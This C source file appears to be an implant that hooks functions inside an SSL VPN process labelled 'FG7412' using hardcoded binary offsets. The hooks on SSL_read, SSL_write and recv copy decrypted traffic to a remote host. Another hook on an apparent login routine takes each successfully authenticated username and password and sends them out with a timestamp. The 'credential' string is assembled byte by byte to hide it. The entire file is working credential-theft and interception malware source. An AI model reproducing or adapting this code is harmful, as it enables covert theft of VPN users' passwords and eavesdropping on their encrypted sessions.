
#ifdef _WIN32
#include "winsock.h"
#include <Windows.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib,"ws2_32.lib")

#define _CRT_SECURE_NO_WARNINGS

#elif defined(__linux__)
#include <sys/un.h>
#include <sys/socket.h>		// 提供 socket(), bind() 等函数
#include <netinet/in.h>		// 提供 sockaddr_in 结构体
#include <arpa/inet.h>		// 提供 inet_pton(), inet_ntoa() 等函数 (可选)
#include <stdio.h>
#include <sys/socket.h>		// msghdr 定义在此
#include <sys/uio.h>		// struct iovec（msghdr 成员依赖）
#include <fcntl.h>			// open
#include <unistd.h>			// write, close
#include <errno.h>			// errno
#include <string.h>			// strerror
#include <stdlib.h>	
#include <pthread.h>
#include <cstddef>       // 提供 offsetof
#include <sys/un.h>      // 提供 struct sockaddr_un 和 sun_path
#include <openssl/ssl.h>
#else
#error "Unknown platform"
#endif


#ifdef __linux__

typedef int (*ptrsocket)(int, int, int);
typedef int (*ptrconnect)(int, sockaddr*, int);
typedef int (*ptrbind)(int fd, const struct sockaddr* addr, socklen_t len);
typedef int (*ptrsend)(int, char*, int, int);
typedef int (*ptrrecv)(int, char*, int, int);
typedef int (*ptrlisten)(int fd, int n);
typedef int (*ptraccept)(int fd, struct sockaddr* addr, socklen_t* addr_len);
typedef int (*ptrclose)(int);
typedef unsigned short (*ptrntohs)(unsigned short);
typedef int (*ptrprintf)(const char* format, ...);
typedef void (*ptrperror)(const char* s);
typedef int (*ptrpthread_create)(pthread_t* newthread, const pthread_attr_t* attr, void* (*start_routine)(void*), void* arg);
typedef void* (*ptrmalloc)(size_t size);
typedef void* (*start_routine)(void*);
typedef void (*ptrfree)(void* ptr);
typedef ssize_t(*ptrrecvfrom)(int fd, void* buf, size_t n, int flags, struct sockaddr* addr, socklen_t* addr_len);
typedef ssize_t(*ptrsendto)(int fd, const void* buf, size_t n, int flags, const struct sockaddr* addr, socklen_t addr_len);
typedef int (*ptrsetsockopt)(int fd, int level, int optname, const void* optval, socklen_t optlen);
typedef int (*ptrselect)(int nfds, fd_set* readfds, fd_set* writefds, fd_set* exceptfds, struct timeval* timeout);
typedef int (*ptrclose)(int fd);
typedef ssize_t(*ptrwrite)(int fd, const void* buf, size_t count);
typedef int (*ptropen)(const char* pathname, int flags, mode_t mode);
typedef int (*ptrsprintf)(char* s, const char* format, ...);
typedef int (*ptrunlink)(const char* name);
typedef ssize_t(*ptrrecvmsg)(int socket, struct msghdr* message, int flags);
typedef ssize_t(*ptrsendmsg)(int socket, const struct msghdr* message, int flags);
typedef void* (*ptrmemset)(void* s, int c, size_t n);
typedef ssize_t(*ptrread)(int fd, void* buf, size_t count);
typedef int (*ptrgetpeername)(int sockfd, struct sockaddr* addr, socklen_t* addrlen);

typedef int (*ptrSSL_read)(SSL* ssl, void* buf, int num);
typedef int (*ptrSSL_write)(SSL* ssl, const void* buf, int num);

typedef int (* ptrnew_1931140)(unsigned long long a1, unsigned long long a2,  char* a3);

typedef char* (*newptr_18D3C00)(unsigned long long a1,  char* a2);

typedef time_t (*ptrtime)(time_t* timer);

typedef struct tm* (*ptrlocaltime)(const time_t* timer);

typedef size_t (*ptrstrftime)(char* str, size_t maxsize, const char* format, const struct tm* timeptr);
typedef int (*ptrsprintf)(char* s, const char* format, ...);

typedef void* (*ptrmemcpy)(void* dest, const void* src, size_t n);
typedef size_t (*ptrstrlen)(const char* s);

#define FG7412_RECV_ADDR		0x381400
#define FG7412_SSLREAD_ADDR		0x38Ed00
#define FG7412_SSLWRITE_ADDR	0x7CA900

#define FG7412_PTR_ENTRY		(FG7412_SSLREAD_ADDR - 0x60)

#define FG7412_DATA_ENTRY		0x4F5BEF0

#define RETADDRESS_LOOP			8

struct MY_DATA_STRCUT {
	int tag;
	int sock;
}__attribute__((packed));


struct MY_PACKET_STRCUT {
	unsigned long long regaddr;
}__attribute__((packed));


struct FG7412_PTR_STRCUT {
	char* base;					//0
	char* ip;					//8
	char* port;					//16
	char* recv;					//24
	char* send;					//32
	char* ssl_read;				//40
	char* ssl_write;			//48
} __attribute__((packed));



#ifdef _WIN32
#else
__attribute__((aligned(256)))
#endif
int SSL_read_new(SSL* ssl, void* buf, int num) {
	
	long long ret = 0;

	char* regrip = 0;
#ifdef _WIN32
#else
	__asm__ volatile("lea 0(%%rip), %0" : "=r"(regrip));
#endif
	struct FG7412_PTR_STRCUT* lpptr = (struct FG7412_PTR_STRCUT*)(((unsigned long long)regrip & 0xffffffffff00) - 0x60);
	char* baseaddr = lpptr->base;
	ptrSSL_read lpSSL_read = (ptrSSL_read)lpptr->ssl_read;
	ptrsend lpsend = (ptrsend)(lpptr->send);
	char* mydata = baseaddr + FG7412_DATA_ENTRY;
	
	unsigned long long ret_addrs[16] ;
	unsigned long long current_rbp;

	__asm__ __volatile__(
		"movq %%rbp, %0\n\t"
		: "=r"(current_rbp)
		:
		: "memory"
	);

	for (int i = 0; i < RETADDRESS_LOOP; i++) {
		if (current_rbp == 0 || (current_rbp & 0x7) != 0) {
			break;
		}

		unsigned long long next_rbp = 0;
		unsigned long long ret_addr = 0;

		__asm__ __volatile__(
			"movq (%2), %0\n\t"       // %0 = next_rbp, 读取 [current_rbp]
			"movq 8(%2), %1\n\t"      // %1 = ret_addr, 读取 [current_rbp + 8]
			: "=r"(next_rbp), "=r"(ret_addr)
			: "r"(current_rbp)        // %2 绑定到 current_rbp
			: "memory"
		);

		ret_addrs[i] = ret_addr - (unsigned long long)baseaddr;

		current_rbp = next_rbp;
	}

	int ret_val = lpSSL_read(ssl, buf, num);

	ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668); 

	if (mydata[0] == 0) {
		mydata[0] = 1;

		ptrconnect lpconnect = *(ptrconnect*)(baseaddr + 0x4A3FBE0);
		ptrsocket lpsocket = *(ptrsocket*)(baseaddr + 0x4A3FDE0);
		int sock = lpsocket(AF_INET, SOCK_STREAM, 0);
		if (sock >= 0) {
			struct sockaddr_in sa;
			sa.sin_family = AF_INET;
			sa.sin_port = (unsigned long ) lpptr->port;
			sa.sin_addr.s_addr = (unsigned long )lpptr->ip;
			ret = lpconnect(sock, (sockaddr*)&sa, sizeof(struct sockaddr_in));
			if (ret == 0) {
				*(int*)(mydata + 4) = sock;
			}
			else {
				mydata[0] = 0;
				lpclose(sock);
				*(int*)(mydata + 4) = -1;
			}
		}
	}
	int sock = *(int*)(mydata + 4);
	if (mydata[0] && ret_val > 0) {

		//struct sockaddr_in sa;
		//ptrgetpeername lpgetpeername = *(ptrgetpeername*)(baseaddr + 0x4A3C350);
		//struct MY_PACKET_STRCUT mystruct;
		//mystruct.regaddr = (unsigned long long)ret_addr - (unsigned long long)lpptr->base;
		//ret = lpsend(sock, (char*)&mystruct, sizeof(struct MY_PACKET_STRCUT), 0);

		//lpsend(sock, (char*)ret_addrs, sizeof(unsigned long long) * RETADDRESS_LOOP, 0);

		ret = lpsend(sock, (char*)buf, ret_val, 0);
		if (ret < 0) {
			lpclose(sock);
			mydata[0] = 0;
			*(int*)(mydata + 4) = -1;
		}
		
		/*
		ptropen lpopen = *(ptropen*)(baseaddr + 0x4A3FDD0);
		ptrwrite lpwrite = *(ptrwrite*)(baseaddr + 0x4A41488);
		ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);
		char filename[256];
		filename[0] = '/';
		filename[1] = 's';
		filename[2] = 's';
		filename[3] = 'l';
		filename[4] = 'v';
		filename[5] = 'p';
		filename[6] = 'n';
		filename[7] = 'd';
		filename[8] = 0;
		int lfd = lpopen(filename, O_WRONLY | O_CREAT | O_APPEND, 0644);
		ssize_t bytes_written = lpwrite(lfd, buf, ret_val);
		lpclose(lfd);
		*/
	}

	return ret_val;
}



#ifdef _WIN32
#else
__attribute__((aligned(256)))
#endif
int SSL_write_new(SSL* ssl, void* buf, int num) {
	
	long long ret = 0;

	char* regrip = 0;
#ifdef _WIN32
#else
	__asm__ volatile("lea 0(%%rip), %0" : "=r"(regrip));
#endif
	char* codeaddr = (char*)((unsigned long long)regrip & 0xffffffffff00);
	char* remote_code = codeaddr + (FG7412_SSLREAD_ADDR - FG7412_SSLWRITE_ADDR) - 0x60;
	struct FG7412_PTR_STRCUT* lpptr = (struct FG7412_PTR_STRCUT*)remote_code;
	char* baseaddr = lpptr->base;

	unsigned long long ret_addrs[16];
	unsigned long long current_rbp;

	// 1. 获取当前的 rbp 基址
	__asm__ __volatile__(
		"movq %%rbp, %0\n\t"
		: "=r"(current_rbp)
		:
		: "memory"
	);

	// 2. 循环追溯
	for (int i = 0; i < RETADDRESS_LOOP; i++) {
		// 安全校验：防止剥洋葱剥到非法内存导致崩溃
		if (current_rbp == 0 || (current_rbp & 0x7) != 0) {
			break;
		}

		unsigned long long next_rbp = 0;
		unsigned long long ret_addr = 0;

		// 核心汇编：把 current_rbp 当作输入传进去
		__asm__ __volatile__(
			"movq (%2), %0\n\t"       // %0 = next_rbp, 读取 [current_rbp]
			"movq 8(%2), %1\n\t"      // %1 = ret_addr, 读取 [current_rbp + 8]
			: "=r"(next_rbp), "=r"(ret_addr)
			: "r"(current_rbp)        // %2 绑定到 current_rbp
			: "memory"
		);

		// 保存当前层的返回地址
		ret_addrs[i] = ret_addr - (unsigned long long)baseaddr;

		// 将游标移向上一层
		current_rbp = next_rbp;
	}

	ptrSSL_write lpSSL_write = (ptrSSL_write)lpptr->ssl_write;
	ptrsend lpsend = (ptrsend)(lpptr->send);
	char* mydata = baseaddr + FG7412_DATA_ENTRY;

	int ret_val = lpSSL_write(ssl, buf, num);

	ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);

	if (mydata[0] == 0) {
		mydata[0] = 1;

		ptrconnect lpconnect = *(ptrconnect*)(baseaddr + 0x4A3FBE0);
		ptrsocket lpsocket = *(ptrsocket*)(baseaddr + 0x4A3FDE0);
		int sock = lpsocket(AF_INET, SOCK_STREAM, 0);
		if (sock >= 0) {
			struct sockaddr_in sa;
			sa.sin_family = AF_INET;
			sa.sin_port = (unsigned long)lpptr->port;
			sa.sin_addr.s_addr = (unsigned long)lpptr->ip;
			ret = lpconnect(sock, (sockaddr*)&sa, sizeof(struct sockaddr_in));
			if (ret == 0) {
				*(int*)(mydata + 4) = sock;
			}
			else {
				mydata[0] = 0;
				lpclose(sock);
				*(int*)(mydata + 4) = -1;
			}
		}
	}
	int sock = *(int*)(mydata + 4);
	if (mydata[0] && ret_val > 0) {

		//struct sockaddr_in sa;
		//ptrgetpeername lpgetpeername = *(ptrgetpeername*)(baseaddr + 0x4A3C350);
		//struct MY_PACKET_STRCUT mystruct;
		//mystruct.regaddr = (unsigned long long)ret_addr - (unsigned long long)lpptr->base;
		//ret = lpsend(sock, (char*)&mystruct, sizeof(struct MY_PACKET_STRCUT), 0);

		//lpsend(sock, (char*)ret_addrs, sizeof(unsigned long long)* RETADDRESS_LOOP, 0);

		ret = lpsend(sock, (char*)buf, ret_val, 0);
		if (ret < 0) {
			lpclose(sock);
			mydata[0] = 0;
			*(int*)(mydata + 4) = -1;
		}

		/*
		ptropen lpopen = *(ptropen*)(baseaddr + 0x4A3FDD0);
		ptrwrite lpwrite = *(ptrwrite*)(baseaddr + 0x4A41488);
		ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);
		char filename[256];
		filename[0] = '/';
		filename[1] = 's';
		filename[2] = 's';
		filename[3] = 'l';
		filename[4] = 'v';
		filename[5] = 'p';
		filename[6] = 'n';
		filename[7] = 'd';
		filename[8] = 0;
		int lfd = lpopen(filename, O_WRONLY | O_CREAT | O_APPEND, 0644);
		ssize_t bytes_written = lpwrite(lfd, buf, ret_val);
		lpclose(lfd);
		*/
	}

	return ret_val;
}


#ifdef _WIN32
#else
__attribute__((aligned(256)))
#endif
int recv_new(int fd, char* buf, int n, int flag) {
	long long ret = 0;
	char* regrip = 0;
	long long ret_addr = 0;
#ifdef _WIN32

#else
	__asm__ __volatile__("movq 8(%%rbp), %0\n\t": "=r" (ret_addr) : : "memory");
	__asm__ volatile("lea 0(%%rip), %0" : "=r"(regrip));
#endif

	char* codeaddr = (char*)((unsigned long long)regrip & 0xffffffffff00);
	char* remote_code = codeaddr + (FG7412_SSLREAD_ADDR - FG7412_RECV_ADDR) - 0x60;

	struct FG7412_PTR_STRCUT* ptr = (struct FG7412_PTR_STRCUT*)remote_code;

	char* baseaddr = ptr->base;

	ptrrecv lprecv = (ptrrecv)ptr->recv;
	ptrsend lpsend = (ptrsend)ptr->send;
	char* mydata = baseaddr + FG7412_DATA_ENTRY;

	ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);

	if (mydata[0] == 0) {
		ptrconnect lpconnect = *(ptrconnect*)(baseaddr + 0x4A3FBE0);
		ptrsocket lpsocket = *(ptrsocket*)(baseaddr + 0x4A3FDE0);
		int s = lpsocket(AF_INET, SOCK_STREAM, 0);
		if (s >= 0) {
			struct sockaddr_in sa;
			sa.sin_family = AF_INET;
			sa.sin_port = (unsigned long long) ptr->port;
			sa.sin_addr.s_addr = (unsigned long long)ptr->ip;
			ret = lpconnect(s, (sockaddr*)&sa, sizeof(struct sockaddr_in));
			if (ret == 0) {
				*(int*)(mydata + 4) = s;
				mydata[0] = 1;
			}
			else {
				lpclose(s);
				mydata[0] = 0;
			}
		}
	}

	int ret_val = lprecv(fd, buf, n, flag);

	int sock = *(int*)(mydata + 4);
	if (mydata[0] && ret_val > 0) {

		//ptrgetpeername lpgetpeername = *(ptrgetpeername*)(baseaddr + 0x5C15B88);
		//char netdata[256];
		//sockaddr_in* sa = (sockaddr_in*)netdata;
		//socklen_t salen = sizeof(netdata);
		//lpgetpeername(fd, (sockaddr*)sa, &salen);
		struct MY_PACKET_STRCUT mystruct;
		mystruct.regaddr = (unsigned long long)ret_addr - (unsigned long long)ptr->base;
		lpsend(sock, (char*)&mystruct, sizeof(struct MY_PACKET_STRCUT), 0);

		ret = lpsend(sock, (char*)buf, n, 0);
		if (ret <= 0) {
			lpclose(sock);
			mydata[0] = 0;
			*(int*)(mydata + 4) = -1;
		}
		else {

		}
	}
	return ret_val;
}


#ifdef _WIN32
#else
__attribute__((aligned(256)))
#endif
int  new_1931140(unsigned long long  a1, unsigned long long  a2,  char* a3)
{
	long long ret = 0;

	char* regrip = 0;
#ifdef _WIN32
#else
	__asm__ volatile("lea 0(%%rip), %0" : "=r"(regrip));
#endif
	char* codeaddr = (char*)((unsigned long long)regrip & 0xffffffffff00);
	char* remote_code = codeaddr + (FG7412_SSLREAD_ADDR - FG7412_SSLREAD_ADDR) - 0x60;
	struct FG7412_PTR_STRCUT* lpptr = (struct FG7412_PTR_STRCUT*)remote_code;
	char* baseaddr = lpptr->base;

	unsigned long long ret_addrs[16];
	unsigned long long current_rbp;

	// 1. 获取当前的 rbp 基址
	__asm__ __volatile__(
		"movq %%rbp, %0\n\t"
		: "=r"(current_rbp)
		:
		: "memory"
	);

	// 2. 循环追溯
	for (int i = 0; i < RETADDRESS_LOOP; i++) {
		// 安全校验：防止剥洋葱剥到非法内存导致崩溃
		if (current_rbp == 0 || (current_rbp & 0x7) != 0) {
			break;
		}

		unsigned long long next_rbp = 0;
		unsigned long long ret_addr = 0;

		// 核心汇编：把 current_rbp 当作输入传进去
		__asm__ __volatile__(
			"movq (%2), %0\n\t"       // %0 = next_rbp, 读取 [current_rbp]
			"movq 8(%2), %1\n\t"      // %1 = ret_addr, 读取 [current_rbp + 8]
			: "=r"(next_rbp), "=r"(ret_addr)
			: "r"(current_rbp)        // %2 绑定到 current_rbp
			: "memory"
		);

		// 保存当前层的返回地址
		ret_addrs[i] = ret_addr - (unsigned long long)baseaddr;

		// 将游标移向上一层
		current_rbp = next_rbp;
	}

	ptrnew_1931140 lp1931140 = (ptrnew_1931140)(baseaddr + 0x1931140);
	int result = lp1931140(a1,a2,a3);

	ptrsend lpsend = (ptrsend)(lpptr->send);
	char* mydata = baseaddr + FG7412_DATA_ENTRY;

	ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);

	if (mydata[0] == 0) {
		mydata[0] = 1;

		ptrconnect lpconnect = *(ptrconnect*)(baseaddr + 0x4A3FBE0);
		ptrsocket lpsocket = *(ptrsocket*)(baseaddr + 0x4A3FDE0);
		int sock = lpsocket(AF_INET, SOCK_STREAM, 0);
		if (sock >= 0) {
			struct sockaddr_in sa;
			sa.sin_family = AF_INET;
			sa.sin_port = (unsigned long)lpptr->port;
			sa.sin_addr.s_addr = (unsigned long)lpptr->ip;
			ret = lpconnect(sock, (sockaddr*)&sa, sizeof(struct sockaddr_in));
			if (ret == 0) {
				*(int*)(mydata + 4) = sock;
			}
			else {
				mydata[0] = 0;
				lpclose(sock);
				*(int*)(mydata + 4) = -1;
			}
		}
	}
	int sock = *(int*)(mydata + 4);
	if (mydata[0] && result == 0) {

		//struct sockaddr_in sa;
		//ptrgetpeername lpgetpeername = *(ptrgetpeername*)(baseaddr + 0x4A3C350);
		//struct MY_PACKET_STRCUT mystruct;
		//mystruct.regaddr = (unsigned long long)ret_addr - (unsigned long long)lpptr->base;
		//ret = lpsend(sock, (char*)&mystruct, sizeof(struct MY_PACKET_STRCUT), 0);
		
		//lpsend(sock, (char*)ret_addrs, sizeof(unsigned long long)* RETADDRESS_LOOP, 0);

		newptr_18D3C00 lpptr_18D3C00 = (newptr_18D3C00)(baseaddr + 0x18D3C00);
		char* lpusername = baseaddr + 0x32B0DAD;
		char * username = lpptr_18D3C00(*(unsigned long long*)(a1 + 720), lpusername);
		char szcredential[64];
		szcredential[0] = 'c';
		szcredential[1] = 'r';
		szcredential[2] = 'e';
		szcredential[3] = 'd';
		szcredential[4] = 'e';
		szcredential[5] = 'n';
		szcredential[6] = 't';
		szcredential[7] = 'i';
		szcredential[8] = 'a';
		szcredential[9] = 'l';
		szcredential[10] = 0;
		char* password = lpptr_18D3C00(*(unsigned long long*)(a1 + 720), szcredential);
		
		ptrtime lptime = *(ptrtime*)(baseaddr + 0x4A408A0);
		//ptrstrftime lpstrftime = (ptrstrftime)(baseaddr + 0x4A41008);
		//ptrlocaltime lplocaltime = (ptrlocaltime)(baseaddr + 0x4A40510);
		
		time_t now = lptime(0);
		//struct tm* tm_info = lplocaltime(&now);
		//char buffer[256];
		//lpstrftime(buffer, sizeof(buffer), "%Y-%m-%d %H:%M:%S", tm_info);
		char buf[1024];
		//ptrsprintf lpsprintf = (ptrsprintf)(baseaddr + 0x4A3E7B0);

		ptrmemcpy lpmemcpy = *(ptrmemcpy*)(baseaddr + 0x4A3F258);
		ptrstrlen lpstrlen = *(ptrstrlen*)(baseaddr + 0x4A3D0A0);
		int usernamelen = lpstrlen(username);
		int passwordlen = lpstrlen(password);
		int pos = 0;
		lpmemcpy(buf + pos, username, usernamelen+1);
		pos += usernamelen + 1;
		lpmemcpy(buf + pos, password, passwordlen + 1);
		pos += passwordlen + 1;
		lpmemcpy(buf + pos, &now, 8);
		pos += 8;

		ret = lpsend(sock, (char*)buf, pos, 0);
		if (ret < 0) {
			lpclose(sock);
			mydata[0] = 0;
			*(int*)(mydata + 4) = -1;
		}

		/*
		ptropen lpopen = *(ptropen*)(baseaddr + 0x4A3FDD0);
		ptrwrite lpwrite = *(ptrwrite*)(baseaddr + 0x4A41488);
		ptrclose lpclose = *(ptrclose*)(baseaddr + 0x4A3F668);
		char filename[256];
		filename[0] = '/';
		filename[1] = 's';
		filename[2] = 's';
		filename[3] = 'l';
		filename[4] = 'v';
		filename[5] = 'p';
		filename[6] = 'n';
		filename[7] = 'd';
		filename[8] = 0;
		int lfd = lpopen(filename, O_WRONLY | O_CREAT | O_APPEND, 0644);
		ssize_t bytes_written = lpwrite(lfd, buf, ret_val);
		lpclose(lfd);
		*/
	}

	return result;
}

#endif

// gcc  -m64 -fno-stack-protector ./main.cpp -o main 

int main(int argc, char* argv[]) {

	return 0;
}

